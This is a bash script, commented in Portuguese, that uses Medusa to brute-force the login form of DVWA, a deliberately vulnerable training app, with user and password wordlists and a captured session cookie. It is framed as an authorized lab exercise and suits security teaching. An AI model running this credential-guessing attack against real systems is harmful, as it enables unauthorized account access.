#!/usr/bin/env bash
#
# dvwa_bruteforce.sh
# Automação de tentativas de login no formulário web do DVWA com Medusa.
# Uso exclusivo em laboratório autorizado (DVWA com Security Level = low).
#
# IMPORTANTE: antes de rodar este script, capture a requisição de login real
# (via DevTools do navegador ou Burp Suite) para confirmar:
#   1) os nomes exatos dos campos do formulário (username, password, Login)
#   2) a string que identifica falha de login (ex.: "login.php" no redirect,
#      ou a mensagem "Login failed")
#   3) o cookie de sessão (PHPSESSID) válido, obtido ao carregar a página de login
#
# Uso: ./dvwa_bruteforce.sh <IP_ALVO> <PHPSESSID>

set -euo pipefail

TARGET="${1:?Informe o IP do alvo. Uso: $0 <IP_ALVO> <PHPSESSID>}"
SESSION="${2:?Informe o valor do cookie PHPSESSID capturado no navegador.}"
USERS="../wordlists/users.txt"
PASSWORDS="../wordlists/passwords.txt"

echo "[*] Iniciando ataque automatizado contra o formulário de login do DVWA em $TARGET ..."

medusa -h "$TARGET" \
       -U "$USERS" \
       -P "$PASSWORDS" \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m DENY-SIGNAL:"login.php" \
       -m FORM-DATA:"username=&password=&Login=Login" \
       -m COOKIE:"PHPSESSID=${SESSION}; security=low" \
       -T 4

echo "[*] Concluído. Verifique a saída acima por credenciais válidas (ACCOUNT FOUND)."
echo "[*] Valide manualmente em: http://${TARGET}/dvwa/login.php"
